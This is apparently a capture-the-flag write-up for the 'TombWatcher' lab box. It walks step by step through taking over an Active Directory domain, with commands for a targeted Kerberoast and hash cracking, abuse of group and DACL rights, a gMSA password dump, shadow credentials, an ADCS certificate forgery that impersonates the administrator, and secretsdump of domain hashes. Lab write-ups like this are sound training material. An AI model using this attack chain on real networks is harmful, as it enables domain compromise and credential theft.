---
publish: true
title: TombWatcher
created: 2026-12-10T23:29:02.924Z
modified: 2026-12-31T05:16:05.515Z
---

![](<attachments/Pasted image 20261231001500.png>)

Initial Nmap Scan:
```
sudo nmap -sC -sV -Pn -oA nmap_scan 10.129.230.183
```

Nmap result:
```
PORT     STATE SERVICE       VERSION  
53/tcp   open  domain        Simple DNS Plus  
80/tcp   open  http          Microsoft IIS httpd 10.0  
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-11 05:57:46Z)  
135/tcp  open  msrpc         Microsoft Windows RPC  
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn  
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: tombwatcher.htb, Site: Default-First-Site-Name)  
|_ssl-date: 2026-12-11T06:00:54+00:00; +3h59m24s from scanner time.  
| ssl-cert: Subject: commonName=DC01.tombwatcher.htb  
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.tombwatcher.htb  
| Not valid before: 2026-12-11T05:50:35  
|_Not valid after:  2027-12-11T05:50:35  
445/tcp  open  microsoft-ds?  
464/tcp  open  kpasswd5?  
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0  
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: tombwatcher.htb, Site: Default-First-Site-Name)  
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: tombwatcher.htb, Site: Default-First-Site-Name)  
| ssl-cert: Subject: commonName=DC01.tombwatcher.htb  
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.tombwatcher.htb  
| Not valid before: 2026-12-11T05:50:35  
|_Not valid after:  2027-12-11T05:50:35  
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: tombwatcher.htb, Site: Default-First-Site-Name)  
| ssl-cert: Subject: commonName=DC01.tombwatcher.htb  
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.tombwatcher.htb  
| Not valid before: 2026-12-11T05:50:35  
|_Not valid after:  2027-12-11T05:50:35  
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)  
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

I want to get as much initial enumeration as possible on each of these ports. If I receive a credential pair at the start of a box, and LDAP is open, I usually will setup my bloodhound instance first. 

I usually deploy it by docker
```
sudo apt install docker.io
```

then for the configuration to build it
```
curl -L https://ghst.ly/getbhce -o docker-compose.yml

docker-compose pull && docker-compose up -d
```

After waiting a while for this to finish, we can pull the default password our instance loaded with.

```
sudo docker-compose logs bloodhound | grep -i passw
```

Our instance should be hosted on http://locahost:8080. After logging in, it's going to prompt us for the data. Running the following scan should generate a zip file with it:
```
bloodhound-ce-python -u henry -p 'H3nry_987TGV!' -d tombwatcher.htb \  
 -ns 10.129.232.167 --dns-tcp --dns-timeout 15 \  
 -dc DC01.tombwatcher.htb -c All --zip
```

Once we upload it, we'll have our AD environment essentially in this graph. We'll start with Henry and label him as "owned"

It appears Henry has a WriteSPN control over Alfred. 
![](<attachments/Pasted image 20261210214358.png>)

I go to initiate the targeted kerberoast tool against alfred
```
python targetedKerberoast.py -d tombwatcher.htb -u henry -p 'H3nry_987TGV!' --dc-ip 10.129.232.167 --request-user alfred -o ../victimhash
```

which we receive the following error:
```
[!] Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

Syncing our clocks as so while running the command simultaneously:
```
faketime "$(ntpdate -q 10.129.232.167 | cut -d ' ' -f 1,2)" python targetedKerberoast.py -d tombwatcher.htb -u henry -p 'H3nry_987TGV!' --dc-ip 10.129.232.167 --request-user alfred -o ../victimhash
```

We get the following hash:
```
$krb5tgs$23$*Alfred$TOMBWATCHER.HTB$tombwatcher.htb/Alfred*$027d18a07541b89839702fac46cdb489$1b<SNIP>
```

we crack the hash using john:
```
john victimhash --wordlist=../../../../rockyou.txt
```

and we receive the following password:
![](<attachments/Pasted image 20261210220533.png>)

Following the attack chain here, it looks like Alfred will be able to add himself to the Infrastructure group:
![](<attachments/Pasted image 20261210220640.png>)

```
bloodyad -d 'tombwatcher.htb' -u 'Alfred' -p '<password>' --host '10.129.232.167' add groupMember INFRASTRUCTURE Alfred
```

which confirms we added him. 

Now that we are in the Infrastructure group, we have outbound control towards the ANSIBLE_DEV$ Machine
![](<attachments/Pasted image 20261210221643.png>)



We successfully were able to abuse this using the gMSAdumper.py tool: https://github.com/micahvandeusen/gMSADumper/blob/main/gMSADumper.py
![](<attachments/Pasted image 20261212134708.png>)

Using this information, we can utilize a PtH technique in order to change Sam's password:
![](<attachments/Pasted image 20261212134946.png>)


```
bloodyad --host 10.129.232.167 -d "tombwatcher.htb" -u "ANSIBLE_DEV$" -p "<hash>" set password "sam" "NewP@ssw0rd2022"  
```

After running this, the password for "Sam" has successfully been changed. I just checked authentication with smbclient:

![](<attachments/Pasted image 20261212144619.png>)

The attack path continues below to our next user, John:

![859](<attachments/Pasted image 20261212141017.png>)

We will have to take ownership over John, give ourselves control to right his DACL, and then generate a shadow credential:

```
bloodyad --host 10.129.232.167 -d tombwatcher.htb -u sam -p 'NewP@ssw0rd2022' set owner john sam
```

```
bloodyad --host 10.129.232.167 -d tombwatcher.htb -u sam -p 'NewP@ssw0rd2022' add genericAll john sam
```

```
bloodyad --host 10.129.232.167 -d tombwatcher.htb -u sam -p 'NewP@ssw0rd2022' add shadowCredentials john
```

(Screenshot of the sequence real time)
![](<attachments/Pasted image 20261214221806.png>)

Since we also retrieved John's NT Hash, we were able to remote in using the WinRM service to obtain his user flag.

![](<attachments/Pasted image 20261212151530.png>)

I noticed this user has access to the ADCS (Active Directory Certificate Services). I run the following command to retrieve some information:

```
certipy-ad find -u john@tombwatcher.htb -hashes :<hash> -dc-ip 10.129.232.167 -vulnerable -stdout
```

![](<attachments/Pasted image 20261213151628.png>)

After enumerating this some more, it appears there really isn't any useful information. I decided to head back to the WinRM session and enumerate the host. After going through my thorough to-do list, we stumbled across this deleted object, with the following command:

```
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects
```

![](<attachments/Pasted image 20261213171316.png>)

This is certainly an interesting account, so I restored it. 

```
Restore-ADObject -Identity '938182c3-bf0b-410a-9aaa-45c8e1a02ebf'
```

I re-ran a bloodhound scan for ease of enumeration, and now the CERT_ADMIN account actually appears. We have GenericAll privileges over this object:
![887](<attachments/Pasted image 20261213173441.png>)

Back in our WinRM session, we can enable the restored account
```
Enable-ADAccount -Identity cert_admin
```



Then we will set a new password for it as well:
```
Set-ADAccountPassword -Identity cert_admin -Reset -NewPassword (ConvertTo-SecureString "NewP@ssw0rd2022" -AsPlainText -Force)
```

Now we will see if we can get the administrator certificate:
```
certipy-ad req -u cert_admin@tombwatcher.htb -p 'NewP@ssw0rd2022' -dc-ip 10.129.232.167 -ca tombwatcher-CA-1 -template WebServer -upn administrator@tombwatcher.htb -sid S-1-5-21-1392491010-1358638721-2126982587-500 -application-policies 'Client Authentication'
```

Which appeared to be successful:
![](<attachments/Pasted image 20261213180307.png>)

After getting this file, we were able to hop into an ldap shell
```
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.232.167 -ldap-shell
```

which we then added our John user to the domain admins group
```
add_user_to_group john "Domain Admins"
```

This allows us to execute secretsdump 
```
impacket-secretsdump -hashes ':<hash>' "tombwatcher.htb/john@10.129.232.167"
```

We successfully dumped them:
![](<attachments/Pasted image 20261213182016.png>)

Using the administrator hash we retrieved, we were able to pass the has (Like earlier with John's account) over WinRM
![](<attachments/Pasted image 20261213182104.png>)

Which gets us the root flag:
![](<attachments/Pasted image 20261213182150.png>)